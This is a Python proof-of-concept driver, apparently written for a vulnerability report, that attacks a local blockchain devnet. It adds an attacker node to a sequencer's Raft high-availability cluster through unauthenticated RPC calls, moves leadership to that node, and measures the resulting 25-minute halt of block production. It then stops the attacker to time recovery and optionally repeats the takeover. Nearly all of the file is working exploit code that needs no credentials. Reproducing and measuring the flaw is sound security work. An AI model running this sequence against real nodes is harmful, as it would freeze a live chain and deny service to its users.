#!/usr/bin/env python3
"""H-M-21 Raft HA PoC driver — RUN5 (freeze persistence + handback).
Runs on the GitHub Actions host against the local devnet cluster (all
localhost ports, no live probing, no funds).

RUN5 DESIGN (re-scope halt/DoS variant, High — user decision 8 Des 2026):
the attacker is NATURAL: the patched binary is env-gated and
MORPH_POC_FAKE_SIGN is NOT set (see poc/attacker-compose.yml), so every
patch branch is inert and the attacker node behaves as STOCK — keyless
leader, no production loop — exactly as in run3. Run5 does NOT repeat the
run3-vs-run4 question (already answered); it closes the two open items in
§4.2 of the re-scope file:

  1. FREEZE PERSISTENCE — observe the freeze for 25 minutes (run3 only
     showed >=5 min), sampling head every 60 s (timestamp + head per node
     + L1 head). Freeze = L2 heads constant while L1 keeps advancing.
  2. HANDBACK — stop the attacker container and measure whether the chain
     recovers on its own: new leader, time to first committed block.
  3. (OPTIONAL) RE-TAKEOVER — one tug-of-war cycle after recovery: restart
     the attacker, transfer leadership back to it, confirm re-freeze for
     3 min, hand back to ha-node-0, confirm recovery again. Non-gating:
     a failure here is recorded, it does not flip the run verdict.

Chain under test:
  1. JOIN:    ha_addServerAsVoter(attacker-node) via unauthenticated HA RPC.
  2. CATCHUP: attacker node + EL join and replay the Raft log to cluster head.
  3. TRANSFER: ha_transferLeaderToServer(attacker-node) via unauthenticated
              HA RPC; attacker becomes Raft leader.
  4. STOCK:   verify the patch is INACTIVE on the attacker (0 POC-FAKE-SIGN
              lines, 0 "Starting role check routine" lines) — the run is
              invalid if the patch fires.
  5. FREEZE:  25 min of 60 s samples; L2 frozen at H, L1 advancing.
  6. HANDBACK: docker stop attacker-node -> new leader + first block, timed.
  7. RETAKE:  (optional) restart attacker, re-takeover, re-freeze 3 min,
              hand back to ha-node-0, recovery again.

Gates: G0 = this script runs end to end; G1 = compare with run3/run4
RESULT.json (same takeover, longer freeze, handback measured); G2 = freeze
25 min + handback measured from logs/state (never from "RPC returned
success" alone); G3 = steps 1+3 executed here, by this separate process,
with no Authorization header and no key material.

Writes poc/RESULT.json and prints a VERDICT block. Exit 0 only if every
gate passes; exit 1 otherwise (logs/artifacts are still uploaded).
"""
import datetime
import json
import os
import subprocess
import sys
import time
import urllib.request

# ---- endpoints (published localhost ports from the compose files) ----
HA = ["http://127.0.0.1:9501", "http://127.0.0.1:9601", "http://127.0.0.1:9701"]
HA0 = HA[0]
ATK_RPC = "http://127.0.0.1:9801"
HA_EL = ["http://127.0.0.1:9145", "http://127.0.0.1:9245", "http://127.0.0.1:9345"]
ATK_EL = "http://127.0.0.1:9445"
EL0 = "http://127.0.0.1:8545"   # node-0 fullnode EL
EL1 = "http://127.0.0.1:8645"   # node-1 fullnode EL
L1_EL = "http://127.0.0.1:9545"  # layer1-el (geth) published port

ATK_ID = "attacker-node"
ATK_ADDR = "attacker-node:9400"
HONEST_ID = "ha-node-0"
HONEST_ADDR = "ha-node-0:9400"

FREEZE_MINUTES = 25   # run5 freeze observation window (run3: only ~5 min)
RETAKE_FREEZE_SECONDS = 180  # re-freeze observation in the optional phase 7

RESULT = {"run_label": os.environ.get("POC_RUN_LABEL", "run5-g1"),
          "morph_ref": "b65aae416f30423a6cbc12290d52aaf1acc0063d",
          "tm_ref": "v0.3.12 (c6602384)",
          "phases": {}, "gates": {}, "fake_block": {}, "heads": {},
          "freeze_head": None, "handback": {}}


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def now_iso(epoch=None):
    dt = datetime.datetime.fromtimestamp(
        epoch if epoch is not None else time.time(),
        tz=datetime.timezone.utc)
    return dt.isoformat().replace("+00:00", "Z")


def rpc(url, method, params=None, timeout=10):
    """Plain JSON-RPC POST. No Authorization header is ever sent (G3)."""
    body = json.dumps({"jsonrpc": "2.0", "id": 1,
                       "method": method, "params": params or []}).encode()
    req = urllib.request.Request(url, data=body,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        out = json.load(resp)
    if "error" in out:
        raise RuntimeError(f"{method} -> {out['error']}")
    return out.get("result")


def eth_block_number(url):
    return int(rpc(url, "eth_blockNumber"), 16)


def eth_block_by_number(url, n):
    return rpc(url, "eth_getBlockByNumber", [hex(n), False])


def ha_membership(url):
    return rpc(url, "ha_clusterMembership")


def ha_leader(url):
    return rpc(url, "ha_leaderWithID")


def docker_logs(container, tail=3000):
    r = subprocess.run(["docker", "logs", "--tail", str(tail), container],
                       capture_output=True, text=True, timeout=120)
    return r.stdout + r.stderr


def docker(*args, timeout=120):
    """Run a docker CLI command; returns (returncode, combined output)."""
    r = subprocess.run(["docker", *args], capture_output=True, text=True,
                       timeout=timeout)
    return r.returncode, (r.stdout + r.stderr).strip()


def sample_heads():
    """One freeze-observation sample: timestamp + every head + leader."""
    leader = ha_leader(HA0)
    return {"t": now_iso(),
            "epoch": int(time.time()),
            "leader": (leader or {}).get("id"),
            "ha": [eth_block_number(u) for u in HA_EL],
            "atk_el": eth_block_number(ATK_EL),
            "fn": [eth_block_number(EL0), eth_block_number(EL1)],
            "l1": eth_block_number(L1_EL)}


def wait_until(desc, fn, timeout, poll=5):
    """fn() -> (ok, detail). Returns (ok, detail, elapsed)."""
    t0 = time.time()
    last = None
    while time.time() - t0 < timeout:
        try:
            ok, last = fn()
        except Exception as e:  # noqa: BLE001 - keep polling through blips
            last = f"error: {e}"
            ok = False
        if ok:
            return True, last, time.time() - t0
        time.sleep(poll)
    return False, last, time.time() - t0


def phase(name):
    log(f"=== PHASE {name} ===")
    RESULT["phases"][name] = {"status": "running"}


def done(name, ok, evidence):
    RESULT["phases"][name] = {"status": "PASS" if ok else "FAIL",
                              "evidence": evidence}
    log(f"--- PHASE {name}: {'PASS' if ok else 'FAIL'} — {evidence}")
    return ok


def main():
    overall = True

    # ---- PHASE 0: cluster healthy (precondition, not a gate) ----
    phase("0-cluster-healthy")
    def healthy():
        try:
            leader = ha_leader(HA0)
            h0 = eth_block_number(HA_EL[0])
            h1 = eth_block_number(HA_EL[1])
            h2 = eth_block_number(HA_EL[2])
            f0 = eth_block_number(EL0)
            # Heads may differ by a block between sequential polls (2s/block).
            ok = bool(leader and leader.get("id")) and h0 > 0 and \
                abs(h0 - h1) <= 1 and abs(h0 - h2) <= 1
            return ok, {"leader": leader, "ha_heads": [h0, h1, h2],
                        "fullnode_heads": [f0, eth_block_number(EL1)],
                        "no_auth_log_on_ha_node_0":
                            "write APIs are unprotected" in docker_logs(
                                "ha-node-0", tail=500)}
        except Exception as e:  # noqa: BLE001
            return False, f"error: {e}"
    ok, ev, _ = wait_until("cluster healthy", healthy, timeout=900, poll=10)
    overall &= done("0-cluster-healthy", ok, ev)
    if not ok:
        return finish(overall)
    RESULT["heads"]["pre_attack_ha"] = ev["ha_heads"]
    RESULT["heads"]["pre_attack_fullnode"] = ev["fullnode_heads"]

    # ---- PHASE 1: JOIN via unauthenticated RPC (G3-a) ----
    phase("1-join-noauth")
    try:
        # Suffrage is an int on the wire (hashicorp/raft enum): 0=Voter.
        m0 = ha_membership(HA0)
        ver = m0["version"]
        members0 = [(s["id"], s["suffrage"]) for s in m0["servers"]]
        try:
            rpc(HA0, "ha_addServerAsVoter", [ATK_ID, ATK_ADDR, ver])
        except RuntimeError:
            # Config version may have moved; retry once with a fresh read.
            ver = ha_membership(HA0)["version"]
            rpc(HA0, "ha_addServerAsVoter", [ATK_ID, ATK_ADDR, ver])
        m1 = ha_membership(HA0)
        members1 = [(s["id"], s["suffrage"]) for s in m1["servers"]]
        atk = [s for s in m1["servers"] if s["id"] == ATK_ID]
        ok = len(atk) == 1 and atk[0]["suffrage"] == 0  # 0 == Voter
        ev = {"before": members0, "after": members1,
              "note": "ha_addServerAsVoter sent with NO Authorization header; "
                      "suffrage 0 == Voter"}
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("1-join-noauth", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 2: attacker node + EL catch up via Raft replay ----
    phase("2-attacker-catchup")
    def caught_up():
        try:
            info = rpc(ATK_RPC, "ha_nodeInfo")
            signers = info.get("signerAddrs", None)
            ah = eth_block_number(ATK_EL)
            hh = eth_block_number(HA_EL[0])
            ok = (signers == []) and ah >= hh - 2 and hh > 0
            return ok, {"attacker_signerAddrs": signers,
                        "attacker_el_head": ah, "ha_el0_head": hh}
        except Exception as e:  # noqa: BLE001
            return False, f"error: {e}"
    ok, ev, _ = wait_until("attacker catch-up", caught_up, timeout=900, poll=10)
    overall &= done("2-attacker-catchup", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 3: TRANSFER leadership to attacker, no token (G3-b) ----
    phase("3-transfer-leader-noauth")
    try:
        rpc(HA0, "ha_transferLeaderToServer", [ATK_ID, ATK_ADDR])
        def is_attacker_leader():
            try:
                l = ha_leader(HA0)
                return (l or {}).get("id") == ATK_ID, l
            except Exception as e:  # noqa: BLE001
                return False, f"error: {e}"
        ok, ev, _ = wait_until("attacker leader", is_attacker_leader,
                               timeout=120, poll=5)
        ev = {"leader": ev, "note": "ha_transferLeaderToServer sent with NO "
              "Authorization header; attacker holds no sequencer key"}
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("3-transfer-leader-noauth", ok, ev)
    if not ok:
        return finish(overall)

    # ---- PHASE 4 (run5): STOCK CHECK — patch must be INACTIVE ----
    # run5 needs the NATURAL keyless-stock attacker (as in run3), not the
    # patched one (run4). The binary still carries the patch strings, but
    # every patch branch is env-gated on MORPH_POC_FAKE_SIGN=1, which is
    # NOT set for run5 — so the attacker must show 0 POC-FAKE-SIGN lines
    # and 0 "Starting role check routine" lines. A fixed 60 s observation
    # (not poll-until-quiet) so a late-firing patch cannot slip through.
    # A failure here means the run is INVALID (patch active), not a
    # mechanism result — stop immediately.
    phase("4-stock-check")
    try:
        t0 = time.time()
        time.sleep(60)
        lg = docker_logs("attacker-node", tail=5000)
        fake_lines = [ln for ln in lg.splitlines() if "POC-FAKE-SIGN" in ln]
        loop_lines = [ln for ln in lg.splitlines()
                      if "Starting role check routine" in ln]
        leader = ha_leader(HA0)
        h_frozen = eth_block_number(HA_EL[0])
        ev = {"poc_fake_sign_lines": len(fake_lines),
              "role_check_routine_lines": len(loop_lines),
              "leader": leader,
              "still_attacker_leader": (leader or {}).get("id") == ATK_ID,
              "frozen_head": h_frozen,
              "observed_seconds": round(time.time() - t0, 1),
              "note": "patch must be INACTIVE for run5: 0 POC lines + "
                      "0 role-check lines; any hit invalidates the run"}
        ok = (not fake_lines) and (not loop_lines) and \
            (leader or {}).get("id") == ATK_ID
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("4-stock-check", ok, ev)
    if not ok:
        return finish(overall)
    h_freeze = ev["frozen_head"]
    RESULT["freeze_head"] = h_freeze
    RESULT["heads"]["freeze_head"] = h_freeze

    # ---- PHASE 5 (run5): FREEZE WINDOW — 25 min of 60 s samples ----
    # Freeze = all HA EL heads == H, attacker EL == H, fullnode heads
    # constant, leader stays attacker, while L1 head strictly advances.
    # If any L2 head moves (or leadership leaves the attacker on its own),
    # the freeze is BROKEN — that is a MECHANISM result: record it and
    # stop (no handback to test, no re-run).
    phase("5-freeze-25min")
    try:
        samples = []
        freeze_broken = None
        fn0_base = fn1_base = None
        for i in range(FREEZE_MINUTES + 1):  # samples at t=0..25 min
            if i > 0:
                time.sleep(60)
            try:
                s = sample_heads()
            except Exception as e:  # noqa: BLE001
                samples.append({"t": now_iso(), "epoch": int(time.time()),
                                "error": str(e)})
                continue
            samples.append(s)
            log(f"freeze sample {i}/{FREEZE_MINUTES}: ha={s['ha']} "
                f"atk_el={s['atk_el']} fn={s['fn']} l1={s['l1']} "
                f"leader={s['leader']}")
            if i == 0:
                fn0_base, fn1_base = s["fn"]
            if s["ha"] != [h_freeze] * 3 or s["atk_el"] != h_freeze:
                freeze_broken = {"at_sample": i, "sample": s,
                                 "reason": "L2 head moved above frozen head"}
                break
            if s["fn"] != [fn0_base, fn1_base]:
                freeze_broken = {"at_sample": i, "sample": s,
                                 "reason": "fullnode head moved during freeze"}
                break
            if s["leader"] != ATK_ID:
                freeze_broken = {"at_sample": i, "sample": s,
                                 "reason": "leadership left attacker "
                                           "without intervention"}
                break
        good = [s for s in samples if "error" not in s]
        l1_advanced = (len(good) >= 2 and
                       good[-1]["l1"] > good[0]["l1"]) if good else False
        freeze_minutes = ((good[-1]["epoch"] - good[0]["epoch"]) / 60.0
                          if len(good) >= 2 else 0.0)
        ev = {"frozen_head": h_freeze,
              "freeze_minutes_target": FREEZE_MINUTES,
              "freeze_minutes_observed": round(freeze_minutes, 2),
              "samples": samples,
              "l1_first": good[0]["l1"] if good else None,
              "l1_last": good[-1]["l1"] if good else None,
              "l1_advanced": l1_advanced,
              "freeze_broken": freeze_broken}
        ok = freeze_broken is None and l1_advanced and \
            freeze_minutes >= FREEZE_MINUTES - 0.5
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("5-freeze-25min", ok, ev)
    if not ok:
        # Mechanism result (freeze did not persist) — report, do not re-run.
        return finish(overall)

    # ---- PHASE 6 (run5): HANDBACK — stop attacker, measure recovery ----
    phase("6-handback")
    try:
        t_stop = time.time()
        rc, out = docker("stop", "-t", "30", "attacker-node", timeout=120)
        rc2, running = docker("inspect", "-f", "{{.State.Running}}",
                              "attacker-node", timeout=60)
        stopped = (rc == 0 and running.strip() == "false")
        ev = {"t_stop": now_iso(t_stop), "t_stop_epoch": int(t_stop),
              "docker_stop_rc": rc, "docker_stop_out": out[:500],
              "container_running_after_stop": running.strip(),
              "stopped": stopped}
        if not stopped:
            ok = False
        else:
            def new_leader():
                try:
                    l = ha_leader(HA0)
                    lid = (l or {}).get("id")
                    return lid is not None and lid != ATK_ID, l
                except Exception as e:  # noqa: BLE001
                    return False, f"error: {e}"
            ok_l, ev_l, el_l = wait_until("new leader", new_leader,
                                         timeout=300, poll=5)
            t_leader = time.time()
            def first_block():
                try:
                    hh = eth_block_number(HA_EL[0])
                    return hh > h_freeze, {"ha_el0_head": hh}
                except Exception as e:  # noqa: BLE001
                    return False, f"error: {e}"
            ok_b, ev_b, el_b = wait_until("first block after handback",
                                         first_block, timeout=300, poll=5)
            t_first = time.time()
            ev.update({
                "new_leader": ev_l,
                "new_leader_found": ok_l,
                "t_new_leader": now_iso(t_leader) if ok_l else None,
                "leader_latency_s": round(t_leader - t_stop, 1) if ok_l else None,
                "first_block": ev_b,
                "first_block_found": ok_b,
                "t_first_block": now_iso(t_first) if ok_b else None,
                "recovery_latency_s": round(t_first - t_stop, 1) if ok_b else None,
            })
            ok = ok_l and ok_b
            RESULT["handback"] = ev
    except Exception as e:  # noqa: BLE001
        ok, ev = False, f"error: {e}"
    overall &= done("6-handback", ok, ev)
    if not ok:
        # Mechanism result (chain did not recover) — report, do not re-run.
        return finish(overall)
    RESULT["heads"]["final_ha"] = [eth_block_number(u) for u in HA_EL]
    RESULT["heads"]["final_fullnode"] = [eth_block_number(EL0),
                                         eth_block_number(EL1)]

    # ---- PHASE 7 (run5, OPTIONAL, non-gating): re-takeover tug-of-war ----
    # One cycle only: restart attacker -> rejoin -> transfer leadership back
    # to it -> re-freeze 3 min -> hand back to ha-node-0 -> recovery again.
    # Recorded for the tug-of-war question; a failure here does NOT flip
    # the run verdict (phases 5+6 already decided it).
    phase("7-retakeover-tug-of-war")
    ev7 = {}
    try:
        t7 = time.time()
        ev7["t_start"] = now_iso(t7)
        rc, out = docker("start", "attacker-node", timeout=60)
        rc2, running = docker("inspect", "-f", "{{.State.Running}}",
                              "attacker-node", timeout=60)
        ev7["docker_start_rc"] = rc
        ev7["container_running_after_start"] = running.strip()
        restarted = (rc == 0 and running.strip() == "true")
        if not restarted:
            ev7["error"] = f"attacker container did not restart: {out[:500]}"
            done("7-retakeover-tug-of-war", False, ev7)
        else:
            def rejoined():
                try:
                    m = ha_membership(HA0)
                    ids = [s["id"] for s in m["servers"]]
                    return ATK_ID in ids, {"members": ids}
                except Exception as e:  # noqa: BLE001
                    return False, f"error: {e}"
            ok_r, ev_r, _ = wait_until("attacker rejoined", rejoined,
                                       timeout=300, poll=10)
            ev7["rejoined"] = ok_r
            ev7["membership"] = ev_r
            if not ok_r:
                done("7-retakeover-tug-of-war", False, ev7)
            else:
                def atk_caught_up():
                    try:
                        ah = eth_block_number(ATK_EL)
                        hh = eth_block_number(HA_EL[0])
                        return ah >= hh - 2, {"attacker_el_head": ah,
                                              "ha_el0_head": hh}
                    except Exception as e:  # noqa: BLE001
                        return False, f"error: {e}"
                ok_c, ev_c, _ = wait_until("attacker EL caught up",
                                           atk_caught_up, timeout=600, poll=10)
                ev7["attacker_caught_up"] = ok_c
                ev7["catchup"] = ev_c
                if not ok_c:
                    done("7-retakeover-tug-of-war", False, ev7)
                else:
                    rpc(HA0, "ha_transferLeaderToServer", [ATK_ID, ATK_ADDR])
                    def is_attacker_leader2():
                        try:
                            l = ha_leader(HA0)
                            return (l or {}).get("id") == ATK_ID, l
                        except Exception as e:  # noqa: BLE001
                            return False, f"error: {e}"
                    ok_l2, ev_l2, _ = wait_until(
                        "attacker leader again", is_attacker_leader2,
                        timeout=120, poll=5)
                    ev7["retakeover_leader"] = ev_l2
                    ev7["retakeover_leader_ok"] = ok_l2
                    if not ok_l2:
                        done("7-retakeover-tug-of-war", False, ev7)
                    else:
                        h2 = eth_block_number(HA_EL[0])
                        ev7["refreeze_head"] = h2
                        refreeze = []
                        refrozen = True
                        for i in range(RETAKE_FREEZE_SECONDS // 60 + 1):
                            if i > 0:
                                time.sleep(60)
                            s = sample_heads()
                            refreeze.append(s)
                            log(f"retake freeze sample {i}: ha={s['ha']} "
                                f"l1={s['l1']} leader={s['leader']}")
                            if s["ha"] != [h2] * 3:
                                refrozen = False
                                break
                        ev7["refreeze_samples"] = refreeze
                        ev7["refrozen_3min"] = refrozen
                        rpc(HA0, "ha_transferLeaderToServer",
                            [HONEST_ID, HONEST_ADDR])
                        def honest_advanced2():
                            try:
                                hh = eth_block_number(HA_EL[0])
                                return hh > h2, {"ha_el0_head": hh}
                            except Exception as e:  # noqa: BLE001
                                return False, f"error: {e}"
                        ok_h2, ev_h2, _ = wait_until(
                            "honest advanced after 2nd handback",
                            honest_advanced2, timeout=300, poll=5)
                        ev7["second_handback_recovered"] = ok_h2
                        ev7["second_handback"] = ev_h2
                        done("7-retakeover-tug-of-war",
                             bool(refrozen and ok_h2), ev7)
    except Exception as e:  # noqa: BLE001
        done("7-retakeover-tug-of-war", False,
             {**ev7, "error": f"error: {e}"})
    try:
        RESULT["heads"]["final_ha_after_retake"] = \
            [eth_block_number(u) for u in HA_EL]
    except Exception as e:  # noqa: BLE001 - optional phase must not kill RESULT
        RESULT["heads"]["final_ha_after_retake"] = f"error: {e}"
    return finish(overall)


def finish(overall):
    ph = RESULT["phases"]
    g = {
        "G0-poc-compiles-and-runs":
            ph.get("0-cluster-healthy", {}).get("status") == "PASS",
        "G1-reproduced-clean-state":
            "run5 — freeze persistence + handback; compare with run3 "
            "RESULT.json (freeze >=5 min) and run4 (patch control)",
        "G2-real-impact-measured":
            all(ph.get(p, {}).get("status") == "PASS" for p in
                ("5-freeze-25min", "6-handback")),
        "G3-unprivileged-trigger":
            all(ph.get(p, {}).get("status") == "PASS" for p in
                ("1-join-noauth", "2-attacker-catchup", "3-transfer-leader-noauth")),
    }
    RESULT["gates"] = g
    RESULT["verdict"] = ("H-M-21 HALT VARIANT CONFIRMED BY EXECUTION — "
                         "freeze 25 min + handback recovered"
                         if overall and g["G2-real-impact-measured"]
                         and g["G3-unprivileged-trigger"]
                         else "NOT CONFIRMED — see failing phases")
    out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "RESULT.json")
    with open(out, "w") as f:
        json.dump(RESULT, f, indent=2)
    print("=" * 70)
    print("VERDICT:", RESULT["verdict"])
    print("GATES:", json.dumps(g, indent=2))
    print("RESULT.json:", out)
    print("=" * 70)
    return 0 if (overall and g["G2-real-impact-measured"]
                 and g["G3-unprivileged-trigger"]) else 1


if __name__ == "__main__":
    sys.exit(main())
